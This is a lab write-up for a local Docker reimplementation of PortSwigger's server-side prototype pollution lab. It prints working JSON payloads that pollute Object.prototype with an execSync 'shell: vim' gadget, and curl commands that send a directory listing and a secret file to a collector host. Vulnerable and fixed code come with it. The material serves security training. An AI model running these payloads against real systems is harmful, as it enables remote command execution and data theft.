# Lab: Exfiltrating sensitive data via server-side prototype pollution

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Node.js/Express + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** exfiltrate the contents of `/home/carlos/secret` via server-side prototype pollution (the `shell`+`input` gadget on `execSync`), then submit the secret using the lab banner's button.
> **Account:** `wiener:peter` — the lab grants admin already (an OWN `isAdmin: true` property), so the whole exercise is the chain *pollution → RCE → out-of-band exfiltration*, not privilege escalation.

A white-box recreation: a vulnerable blog-style Express app (`server.js`, port 4800), a fixed variant (`secure-server.js`, port 4801) and a local stand-in for Burp Collaborator (`collector.js`, port 4802) run side by side. You pollute `Object.prototype` through the address-update endpoint, turn a maintenance-jobs runner into a vim-driven command execution, exfiltrate `carlos`' secret to the "Collaborator", and submit it.

---

## 1. TL;DR — run it

```bash
docker compose up -d --build
```

| Service | URL | What it runs |
|---|---|---|
| `lab` | http://localhost:4800 | **Vulnerable** server (`server.js`) — attack this one |
| `lab-secure` | http://localhost:4801 | **Fixed** server (`secure-server.js`) — compare, see the fix |
| `collector` | http://localhost:4802/logs | Local **Burp Collaborator** stand-in — every OOB interaction lands here |

Log in at http://localhost:4800/login with `wiener:peter`, or run the whole chain:

```bash
py tests\verify_exfil.py        # pure-stdlib (urllib + http.cookiejar), prints RESULT: SOLVED
```

> ⚠ **Version pins matter here.** The image is `node:14-alpine` and `package.json` pins `"express": "4.17.1"` EXACT (no `^`). Express fixed the `json spaces` prototype pollution in 4.17.4, and newer Node no longer resolves `execSync`'s `shell`/`input` through the prototype chain — on current stacks none of these gadgets work. Pollution lives in the process' memory: `docker compose restart lab` gives you a clean slate.

---

## 2. The challenge

The app has three moving parts, exactly like the real lab:

1. **A prototype-pollution source** — `POST /my-account/change-address`. The address form submits flat JSON (`{"address_line_1":…,"sessionId":…}`) which `express.json()` parses and the server merges into your user object with a vulnerable recursive merge. There is **no input filter** in this lab: a raw `"__proto__"` key in the JSON body works directly (`JSON.parse` creates an own `__proto__` data property, and the `dst[k] = dst[k] || {}` merge pattern walks it straight into `Object.prototype`).
2. **A harmless detection sink** — every response is emitted by `res.json()`, which stringifies with the app's `json spaces` setting. That setting is undefined by default and read from a plain settings object, so once `Object.prototype["json spaces"]` is polluted, **every JSON response comes back indented** — a free oracle proving the pollution worked.
3. **A command-execution sink** — `POST /admin/jobs` ("Run maintenance jobs"). Each selected task runs via
   `child_process.execSync('node /app/jobs/<task>.js', { cwd: '/home/carlos' })`.
   The options object has **no own `shell` or `input` properties**, so Node resolves both through the prototype chain. Polluting `Object.prototype.shell = 'vim'` and `Object.prototype.input = ':! <cmd>\n'` makes the "command" run **inside vim**, which executes the ex command `:! <cmd>` typed on its stdin — arbitrary shell commands, from `/home/carlos`.

The exploit quirks that make this lab feel real:

- vim exits with status 1 after consuming the input, so `execSync` **throws** and the jobs are reported as `success: false` — *even though the payload already ran*. In the real lab the same thing happens: the jobs "fail" while the Collaborator interaction still lands.
- With both tasks selected the payload fires **twice** (one polluted `execSync` per task), so you see 2 identical collector hits per exfil step.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — log in and find the source

Log in with `wiener:peter`, open *My account* and change the address once. In the proxy history you now have `POST /my-account/change-address` carrying flat JSON. Also visit the admin panel: **Run maintenance jobs** posts `{"csrf":…,"sessionId":…,"tasks":["db-cleanup","fs-cleanup"]}` to `/admin/jobs`.

### Step 2 — confirm the pollution with `json spaces`

Send the address change with the raw JSON body:

```json
{"address_line_1":"X","__proto__":{"json spaces":10}}
```

The JSON response comes back **indented with 10 spaces** — `res.json()` inherited the polluted setting. Pollution confirmed, zero destructiveness.

### Step 3 — baseline the maintenance jobs

Send `POST /admin/jobs` (both tasks checked) **before** polluting `shell`/`input`:

```json
{"results":[{"description":"Database cleanup","name":"db-cleanup","success":true},
            {"description":"Filesystem cleanup","name":"fs-cleanup","success":true}]}
```

### Step 4 — RCE probe (the Burp Collaborator step, locally)

Pollute the prototype with the `execSync` gadget and point vim at the collector (in the real lab you would use your Burp Collaborator domain):

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! curl -d vim-rce-confirmed http://collector:8888/vim-probe\n"}}
```

Then send `POST /admin/jobs` again. The results flip to `success: false` for both tasks (vim exits 1 → `execSync` throws), **and** the collector records the hits — read `http://localhost:4802/logs` (poll for a few seconds):

```json
[{"time":"2026-10-17T14:48:27.035Z","method":"POST","path":"/vim-probe","body":"vim-rce-confirmed"},
 {"time":"2026-10-17T14:48:29.081Z","method":"POST","path":"/vim-probe","body":"vim-rce-confirmed"}]
```

Two identical hits = the payload ran for each maintenance job. RCE confirmed.

### Step 5 — exfiltrate the directory listing

The jobs run with `cwd: /home/carlos`, so `ls -lah` lists exactly where the secret lives. Pipe through `base64` because the body must be a single POST-able blob (`curl -d @-` reads stdin and sends it as the request body):

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! ls -lah | base64 | curl -d @- http://collector:8888/ls\n"}}
```

`POST /admin/jobs`, then decode the collector entry:

```text
dG90YWwgMTJLCmRyd3hyLXhyLXggMiByb290IHJvb3QgNC4wSyBPY3QgMTcgMTQ6NDggLgpkcnd4ci14ci14…
-> total 12K
   drwxr-xr-x 2 root root 4.0K … .
   drwxr-xr-x 1 root root 4.0K … ..
   -rw-r--r-- 1 root root   29 … secret        ← the target file
```

### Step 6 — exfiltrate the secret

```json
{"address_line_1":"X","__proto__":{"shell":"vim","input":":! cat secret | base64 | curl -d @- http://collector:8888/secret\n"}}
```

`POST /admin/jobs`, decode the `POST /secret` entry:

```text
czNjcjN0LXY0bHUzLTlkOGY0YzJiMWE3ZTZkNWY=  ->  s3cr3t-v4lu3-9d8f4c2b1a7e6d5f
```

### Step 7 — submit

`POST /submit-solution` with `answer=s3cr3t-v4lu3-9d8f4c2b1a7e6d5f` → the banner shows **"Solved - congratulations!"**

Raw transcript of the whole chain: [evidence/raw-exfil-transcript.txt](evidence/raw-exfil-transcript.txt).

> The verify script replays steps 1–7 and finally proves the fixed variant is immune: on :4801 the same payloads leave the response compact, the jobs keep succeeding, and **zero** new collector hits appear.

### Why vim works as a "shell"

`execSync`'s `shell` option only accepts the name of an executable (no arguments), the program is always invoked with `-c "<command>"`, and anything you put in the `input` option is written to the child's **stdin**. So the "shell" you pick must (a) tolerate being handed `-c`, and (b) **accept commands from stdin**. Real shells read stdin only when you omit `-c`… but vim happily fits both criteria:

- vim receives `node /app/jobs/db-cleanup.js` as its `-c` argument — garbage as far as it cares — and starts up in the shell's place;
- `input` is then *typed into vim as keystrokes*: `:! <cmd>` is vim's ex command "run `<cmd>` in a shell" (vim suspends itself, executes `/bin/sh -c '<cmd>'`, and resumes);
- the trailing `\n` **simulates pressing Enter** — vim waits for you to confirm the ex command;
- vim then hits EOF on stdin and exits with status 1, so `execSync` throws and the job reports failure — *after* your command already did its job.

That is the whole trick of the official solution: `shell: "vim"` + `input: ":! curl …\n"` is a two-property "shell" that turns a prototype-pollution write into arbitrary command execution.

---

## 4. White-box: the vulnerable code

**The pollution source** (`server.js` → `POST /my-account/change-address`):

```js
function isMergeable(v) { return v !== null && typeof v === 'object' && !Array.isArray(v); }
function merge(dst, src) {
    for (const k of Object.keys(src)) {
        if (isMergeable(src[k])) { dst[k] = dst[k] || {}; merge(dst[k], src[k]); }
        else { dst[k] = src[k]; }
    }
}

app.post('/my-account/change-address', express.json(), (req, res) => {
    const user = /* … session user … */;
    merge(user, req.body || {});        // ← body keys are NOT filtered
    res.json({ username: user.username, /* … */ isAdmin: !!user.isAdmin });
});
```

Why the merge pollutes: `express.json()` uses `JSON.parse`, which creates an **own `"__proto__"` data property** on the parsed body (bypassing the usual setter). In `merge`, the key `"__proto__"` then makes `dst["__proto__"]` resolve to `Object.prototype` — truthy — so the nested object is merged **into `Object.prototype`** itself. (The `dst[k] = dst[k] || {}` pattern is the vulnerability.)

**The RCE sink** (`server.js` → `POST /admin/jobs`):

```js
for (const name of requested) {              // "db-cleanup", "fs-cleanup"
    let success = true;
    try {
        execSync('node /app/jobs/' + name + '.js', { cwd: '/home/carlos' });
        // ^ NO own `shell` / `input` in the options object — Node resolves
        //   both through the (now polluted) prototype chain.
    } catch (err) {
        success = false;                      // polluted runs land here (vim exits 1)
    }
    results.push({ description: meta.description, name: name, success: success });
}
```

Data flow:

```
attacker  POST /my-account/change-address
          {"address_line_1":"X","__proto__":{"shell":"vim","input":":! cat secret | base64 | curl -d @- http://collector:8888/secret\n"}}
             │
             ▼  express.json() keeps an OWN "__proto__" data property
          merge(user, body) → dst["__proto__"] = Object.prototype
             │                → Object.prototype.shell  = "vim"
             │                → Object.prototype.input   = ":! cat secret …\n"
             ▼
attacker  POST /admin/jobs {"tasks":["db-cleanup","fs-cleanup"],…}
             │
             ▼
          execSync('node /app/jobs/db-cleanup.js', { cwd: '/home/carlos' })
             → options.shell === "vim" (prototype chain) → spawns vim with -c
             → options.input typed on vim's stdin → :! runs /bin/sh -c 'cat secret | base64 | curl -d @- http://collector:8888/secret'
             → collector records POST /secret (base64 body)
             → vim exits 1 → execSync throws → results: success:false
             │
             ▼
attacker  GET collector /logs → base64-decode → s3cr3t-v4lu3-9d8f4c2b1a7e6d5f
          POST /submit-solution → "Solved - congratulations!"
```

The exploit needs four conditions: an unfiltered `__proto__` in a JSON body + a merge that walks into `Object.prototype` + a downstream option-object read (`shell`/`input` through the prototype chain) + a "shell" program that accepts commands on stdin (vim).

---

## 5. The fixes

| Layer | Flaw | Fix |
|---|---|---|
| `change-address` | arbitrary-key recursive merge (`dst[k] = dst[k] || {}`) | copy **only the known address fields** via an allowlist (that is all `secure-server.js` changes) |
| JSON boundary | `__proto__` survives parsing as an own data property | validate the body against a schema; reject `__proto__` / `constructor` / `prototype` keys |
| `Object.prototype` | globally mutable | `Object.freeze(Object.prototype)` and/or null-prototype objects (`Object.create(null)`) for untrusted dictionaries |
| `execSync` options | `shell`/`input` resolved through the prototype chain | pass **explicit own** `shell`/`input` (or avoid string commands entirely); never build option objects that inherit from `Object.prototype` |

`secure-server.js` implements the first row only — and that single change kills the entire chain: no pollution ⇒ no `json spaces` oracle (responses stay compact) ⇒ the maintenance jobs keep running under `/bin/sh` ⇒ nothing ever reaches the collector. You can verify that with the same payloads against http://localhost:4801 (step 9 of the verify script does exactly that).

For the full guidance, see PortSwigger's [Preventing prototype pollution vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing): sanitize keys, prevent changes to prototype objects, prevent inheritance (`Object.create(null)`), and use safer alternatives where possible (e.g. a modern `lodash` merge or `Object.assign` with allowlisted keys).

---

## 6. Learning checklist

- [ ] Explain why a `"__proto__"` key in a raw JSON body becomes an own data property, and why `dst[k] = dst[k] || {}` turns that into global pollution.
- [ ] Use the `json spaces` gadget as a harmless detection oracle (and know that Express patched it in 4.17.4).
- [ ] Explain the two properties `execSync` reads through the prototype chain, and the constraints on `shell` (executable name only, invoked with `-c`) and `input` (written to stdin).
- [ ] Explain why vim works as a "shell", and why the trailing `\n` is required.
- [ ] Explain why the jobs report `success: false` even when the exfiltration succeeded.
- [ ] Exfiltrate the directory listing and the secret through the collector, and submit the secret.
- [ ] Show that the allowlist merge in `secure-server.js` breaks the whole chain.

---

## 7. References

- [Lab: Exfiltrating sensitive data via server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution) (PortSwigger Web Security Academy)
- [Server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side) — detection techniques and the `child_process.execSync()` RCE gadget
- [Preventing prototype pollution vulnerabilities](https://portswigger.net/web-security/prototype-pollution/preventing) — PortSwigger's "Preventing vulnerabilities" guidance
- [Server-side prototype pollution: Black-box detection without the DoS](https://portswigger.net/research/server-side-prototype-pollution) — Gareth Heyes, PortSwigger Research

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../../README.md). Source: PortSwigger Web Security Academy — [Exfiltrating sensitive data via server-side prototype pollution](https://portswigger.net/web-security/prototype-pollution/server-side/lab-exfiltrating-sensitive-data-via-server-side-prototype-pollution).*
